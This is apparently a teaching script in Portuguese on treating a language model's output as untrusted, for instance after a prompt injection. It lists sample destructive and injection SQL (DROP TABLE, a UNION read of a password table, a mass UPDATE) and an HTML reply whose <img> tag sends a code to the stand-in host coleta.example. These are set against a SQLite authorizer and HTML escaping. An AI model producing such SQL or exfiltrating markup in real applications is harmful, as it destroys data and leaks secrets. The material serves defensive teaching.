"""A saída do modelo é texto de fora: o que acontece quando ela vira comando ou página.

Aqui não há modelo. As cinco "respostas" abaixo são do tipo que um modelo pode produzir,
por engano ou depois de uma injeção. Uso: python3 resposta.py sql | html
"""

import html
import sqlite3
import sys

RESPOSTAS_SQL = [
    ('pedido comum', "SELECT titulo, preco FROM livros WHERE preco < 2600"),
    ('apagar a tabela', "DROP TABLE livros"),
    ('ler outra tabela', "SELECT nome, senha FROM usuarios"),
    ('junção escondida', "SELECT titulo, preco FROM livros UNION SELECT nome, senha FROM usuarios"),
    ('alterar preços', "UPDATE livros SET preco = 1"),
]


def banco():
    con = sqlite3.connect(':memory:')
    con.executescript(
        """
        CREATE TABLE livros (codigo TEXT, titulo TEXT, preco INTEGER);
        CREATE TABLE usuarios (nome TEXT, senha TEXT);
        INSERT INTO livros VALUES ('001', 'Mar, vento e papel', 3000),
                                  ('002', 'O mapa da praça', 2500),
                                  ('003', 'Caderno de cores', 1800);
        INSERT INTO usuarios VALUES ('admin', 'resumo-da-senha-do-admin');
        """
    )
    return con


def porteiro(acao, alvo, coluna, *_):
    """Chamado pelo SQLite antes de cada operação: só deixa ler a tabela livros."""
    if acao == sqlite3.SQLITE_SELECT:
        return sqlite3.SQLITE_OK
    if acao == sqlite3.SQLITE_READ and alvo == 'livros':
        return sqlite3.SQLITE_OK
    return sqlite3.SQLITE_DENY


def executar(con, comando):
    try:
        return con.execute(comando).fetchall()
    except sqlite3.Error as erro:
        return f'recusado: {erro}'


def main():
    modo = sys.argv[1] if len(sys.argv) > 1 else 'sql'
    if modo == 'sql':
        for nome, comando in RESPOSTAS_SQL:
            livre = banco()
            resultado = executar(livre, comando)
            restam = executar(livre, 'SELECT count(*), min(preco) FROM livros')
            vigiado = banco()
            vigiado.set_authorizer(porteiro)
            protegido = executar(vigiado, comando)
            print(f'{nome} | {comando[:44]}{"…" if len(comando) > 44 else ""}')
            print(f'    sem porteiro | {str(resultado)[:44]} | livros depois: {restam}')
            print(f'    com porteiro | {str(protegido)[:60]}')
    elif modo == 'html':
        resposta = ('A feira abre às 10h. <img src="https://coleta.example/p?c=ZEBRA-4417" '
                    'width="1">')
        print('resposta do modelo |', resposta)
        print('colada na página  | o navegador busca a imagem e entrega o código a coleta.example')
        print('escapada          |', html.escape(resposta)[:70])
        print('                  |', html.escape(resposta)[70:])
    else:
        sys.exit(__doc__)


if __name__ == '__main__':
    main()
